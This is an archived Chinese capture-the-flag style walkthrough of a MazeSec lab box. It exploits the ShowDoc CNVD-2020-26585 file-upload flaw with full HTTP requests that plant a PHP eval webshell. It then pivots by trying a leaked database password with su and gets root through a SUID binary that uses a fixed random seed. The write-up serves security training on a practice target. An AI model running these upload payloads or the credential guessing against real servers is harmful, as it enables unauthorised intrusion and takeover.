---
title: Show[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Show
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: ShowDoc CNVD-2020-26585 漏洞 getshell，利用泄露密码横向移动，逆向分析 auth_monitor SUID 程序通过固定随机种子提权至 root。
license: 版权归原作者所有
content_hash: sha256:3960072a7656e4d0033da127441c936562b0f9f12648c8b274ba4166bb6f096c
---

> **原文标题**：Show[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Show>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

bash

```bash
1rustscan -a 192.168.5.137 --ulimit 5000 -- -sV -sC
2.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
3| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
4| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
5`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
6The Modern Day Port Scanner.
7________________________________________
8: http://discord.skerritt.blog         :
9: https://github.com/RustScan/RustScan :
10 --------------------------------------
11Nmap? More like slowmap.🐢
12
13[~] The config file is expected to be at "C:\\Users\\Administrator\\.rustscan.toml"
14Open 192.168.5.137:22
15Open 192.168.5.137:80
16[~] Starting Script(s)
17[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sV -sC" on ip 192.168.5.137
18Depending on the complexity of the script, results may take some time to appear.
19[~] Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-27 20:13 +0800
20NSE: Loaded 158 scripts for scanning.
21NSE: Script Pre-scanning.
22NSE: Starting runlevel 1 (of 3) scan.
23Initiating NSE at 20:13
24Completed NSE at 20:13, 0.00s elapsed
25NSE: Starting runlevel 2 (of 3) scan.
26Initiating NSE at 20:13
27Completed NSE at 20:13, 0.00s elapsed
28NSE: Starting runlevel 3 (of 3) scan.
29Initiating NSE at 20:13
30Completed NSE at 20:13, 0.00s elapsed
31Initiating ARP Ping Scan at 20:13
32Scanning 192.168.5.137 [1 port]
33Completed ARP Ping Scan at 20:13, 1.41s elapsed (1 total hosts)
34Nmap scan report for 192.168.5.137 [host down, received no-response]
35NSE: Script Post-scanning.
36NSE: Starting runlevel 1 (of 3) scan.
37Initiating NSE at 20:13
38Completed NSE at 20:13, 0.00s elapsed
39NSE: Starting runlevel 2 (of 3) scan.
40Initiating NSE at 20:13
41Completed NSE at 20:13, 0.00s elapsed
42NSE: Starting runlevel 3 (of 3) scan.
43Initiating NSE at 20:13
44Completed NSE at 20:13, 0.00s elapsed
45Read data files from: D:\Nmap
46Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
47Nmap done: 1 IP address (0 hosts up) scanned in 2.13 seconds
48           Raw packets sent: 2 (56B) | Rcvd: 0 (0B)
```

俩端口挺正常，没开什么奇奇怪怪的服务，80 端口运行的是 ShowDoc

搜了一下漏洞发现这篇 PoC [vulhub/showdoc/CNVD-2020-26585/README.zh-cn.md at master · vulhub/vulhub](https://github.com/vulhub/vulhub/blob/master/showdoc/CNVD-2020-26585/README.zh-cn.md)

http

```http
1POST /index.php?s=/home/page/uploadImg HTTP/1.1
2Host: 192.168.5.137
3Accept-Encoding: gzip, deflate, br
4Accept: */*
5Accept-Language: en-US;q=0.9,en;q=0.8
6User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.159 Safari/537.36
7Connection: close
8Cache-Control: max-age=0
9Content-Type: multipart/form-data; boundary=----WebKitFormBoundary0RdOKBR8AmAxfRyl
10Content-Length: 213
11
12------WebKitFormBoundary0RdOKBR8AmAxfRyl
13Content-Disposition: form-data; name="editormd-image-file"; filename="test.<>php"
14Content-Type: text/plain
15
16<?=phpinfo();?>
17------WebKitFormBoundary0RdOKBR8AmAxfRyl--
```

测试了一下发现可用后改成一句话木马

http

```http
1POST /index.php?s=/home/page/uploadImg HTTP/1.1
2Host: 192.168.5.137
3Accept-Encoding: gzip, deflate, br
4Accept: */*
5Accept-Language: en-US;q=0.9,en;q=0.8
6User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.159 Safari/537.36
7Connection: close
8Cache-Control: max-age=0
9Content-Type: multipart/form-data; boundary=----WebKitFormBoundary0RdOKBR8AmAxfRyl
10Content-Length: 213
11
12------WebKitFormBoundary0RdOKBR8AmAxfRyl
13Content-Disposition: form-data; name="editormd-image-file"; filename="test.<>php"
14Content-Type: text/plain
15
16<?php @eval($_POST['cmd']);?>
17------WebKitFormBoundary0RdOKBR8AmAxfRyl--
```

返回：

http

```http
1HTTP/1.1 200 OK
2Date: Mon, 27 Apr 2026 12:37:23 GMT
3Server: Apache/2.4.66 (Debian)
4Expires: Thu, 19 Nov 1981 08:52:00 GMT
5Cache-Control: no-store, no-cache, must-revalidate
6Pragma: no-cache
7Set-Cookie: PHPSESSID=hh6d3b876l96i3rjn2s17ovkcp; path=/
8Vary: Accept-Encoding
9Connection: close
10Content-Type: text/html; charset=utf-8
11Content-Length: 92
12
13{"url":"http:\/\/192.168.5.137\/Public\/Uploads\/2026-04-27\/69ef5883df369.php","success":1}
```

蚁剑连上之后写反弹 shell 并稳定 shell

bash

```bash
1www-data@Show:/$ id
2uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

检查所有配置文件：

bash

```bash
1www-data@Show:~/html$ find . -name "*.php" -o -name "*.conf" -o -name "*.ini" -o -name "config*" | xargs grep -i "password\|passwd\|pwd" 2>/dev/null
2...
3./install/lang.en.php:  "install_success_help"=>'Installation success!The password of the default administrator account is showdoc/123456 ,After login, you can see the management backstage access in the upper right corner.In addition, it is strongly recommended to modify the administrator password .<br>More help :<a href="https://www.showdoc.cc/help-en" target="_blank">https://www.showdoc.cc/help-en</a>',
4...
5./server/Application/Common/Conf/config.php:    'DB_PWD'    => 'showdoc123456',
6...
```

发现默认管理员账号是 `showdoc/123456`（在 `install/lang.en.php`），数据库密码是 `showdoc123456`（在 `server/Application/Common/Conf/config.php`）

查看有哪些用户

bash

```bash
1www-data@Show:~/html$ ls /home -al
2total 16
3drwxr-xr-x  4 root   root   4096 Apr 25 20:07 .
4drwxr-xr-x 18 root   root   4096 Apr 25 06:18 ..
5drwx------  2 l1qin9 l1qin9 4096 Apr 25 22:47 l1qin9
6drwx------  2 mooi   mooi   4096 Apr 25 20:09 mooi
```

# 横向移动

用前面收集到的信息作为密码爆破

bash

```bash
1www-data@Show:~$ echo "123456" | su l1qin9 -c "id" 2>&1
2Password: su: Authentication failure
3www-data@Show:~$ echo "showdoc123456" | su l1qin9 -c "id" 2>&1
4Password: uid=1001(l1qin9) gid=1001(l1qin9) groups=1001(l1qin9),100(users)
5www-data@Show:~$ echo "showdoc" | su l1qin9 -c "id" 2>&1
6Password: su: Authentication failure
7www-data@Show:~$ echo "password" | su l1qin9 -c "id" 2>&1
8Password: su: Authentication failure
9www-data@Show:~$ echo "123456" | su mooi -c "id" 2>&1
10Password: su: Authentication failure
11www-data@Show:~$ echo "showdoc123456" | su mooi -c "id" 2>&1
12Password: uid=1000(mooi) gid=1000(mooi) groups=1000(mooi),100(users)
```

发现用户 `l1qin9` 和 `mooi` 的密码均为 `showdoc123456`

bash

```bash
1l1qin9@Show:~$ id
2uid=1001(l1qin9) gid=1001(l1qin9) groups=1001(l1qin9),100(users)
3l1qin9@Show:~$ ls -al
4total 40
5drwx------ 2 l1qin9 l1qin9  4096 Apr 25 22:47 .
6drwxr-xr-x 4 root   root    4096 Apr 25 20:07 ..
7-rwsr-sr-x 1 root   root   16632 Apr 25 22:43 auth_monitor
8lrwxrwxrwx 1 root   root       9 Apr 25 22:47 .bash_history -> /dev/null
9-rw-r--r-- 1 l1qin9 l1qin9   220 Apr 25 20:07 .bash_logout
10-rw-r--r-- 1 l1qin9 l1qin9  3526 Apr 25 20:07 .bashrc
11-rw-r--r-- 1 l1qin9 l1qin9   807 Apr 25 20:07 .profile
```

bash

```bash
1mooi@Show:~$ id
2uid=1000(mooi) gid=1000(mooi) groups=1000(mooi),100(users)
3mooi@Show:~$ ls -al
4total 24
5drwx------ 2 mooi mooi 4096 Apr 25 20:09 .
6drwxr-xr-x 4 root root 4096 Apr 25 20:07 ..
7-rw-r--r-- 1 mooi mooi  220 Apr 25 20:07 .bash_logout
8-rw-r--r-- 1 mooi mooi 3526 Apr 25 20:07 .bashrc
9-rw-r--r-- 1 mooi mooi  807 Apr 25 20:07 .profile
10-rw-r--r-- 1 root root   44 Apr 25 20:09 user.txt
11mooi@Show:~$ cat user.txt
12flag{user-f5ce64ad520f46e2bcb1dc94dbb6dbd3}
```

# 提权

前面横向到 `l1qin9` 的时候就发现了一个 SUID 文件 `auth_monitor`

SSH 连接靶机把它取出来逆向分析

核心代码如下：

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  int v3;
4  time_t v4;
5  char s[256];
6  int v7;
7  unsigned int buf;
8  FILE *stream;
9  int v10;
10  int fd;
11  int i;
12  unsigned int v13;
13
14  // 生成随机挑战值
15  fd = open("/dev/urandom", 0, envp);
16  if (fd < 0) {
17    v3 = time(0);
18    buf = v3 ^ getpid();
19  } else {
20    read(fd, &buf, 4u);
21    close(fd);
22  }
23
24  // 计算种子值
25  v13 = 0;
26  for (i = 0; i <= 99; ++i) {
27    v13 += buf % (i + 1);
28    v13 ^= **argv;
29  }
30
31  // 初始化随机数生成器
32  s0rand(v13);
33
34  // 生成验证码
35  v10 = rand();
36
37  // 输出界面
38  puts("--- MAZE-SEC ACCESS MONITOR ---");
39  v4 = time(0);
40  printf("SYSTEM_TICK: %ld\n", v4);
41  printf("CHALLENGE_STAMP: %08x\n", buf);
42  printf("ENTER ACCESS CODE: ");
43
44  // 验证
45  if (__isoc99_scanf("%d", &v7) != 1)
46    return 1;
47
48  if (v10 == v7) {
49    // 提权到 root
50    setuid(0);
51    setgid(0);
52    // 读取 root 用户的密码
53    stream = fopen("/root/show.txt", "r");
54    if (stream) {
55      while (fgets(s, 256, stream))
56        printf("%s", s);
57      fclose(stream);
58    }
59  } else {
60    puts("ACCESS DENIED.");
61  }
62  return 0;
63}
```

这个程序的问题在随机数的生成上

c

```c
1void s0rand() {
2  srand(0x539u);  // 固定种子 0x539 = 1337
3}
```

`s0rand()` 固定使用 `srand(0x539)`，传入的参数 `v13` 没有被用上所以完全不用考虑，种子固定后返回值也固定，所以可以直接计算验证码

bash

```bash
1l1qin9@Show:~$ python3 -c "
2import ctypes
3libc = ctypes.CDLL('libc.so.6')
4libc.srand(0x539)
5print(libc.rand())
6"
7292616681
8l1qin9@Show:~$ ./auth_monitor
9--- MAZE-SEC ACCESS MONITOR ---
10SYSTEM_TICK: 1777300428
11CHALLENGE_STAMP: 3eaff99c
12ENTER ACCESS CODE: 292616681
131NOjcN9b9uqUJ0VPYbgi
14l1qin9@Show:~$ su root
15Password: 1NOjcN9b9uqUJ0VPYbgi
16root@Show:/home/l1qin9# cd
17root@Show:~# cat root.txt
18flag{root-64f26bcf00751fcbe2d03d5a7d7c93ef}
```
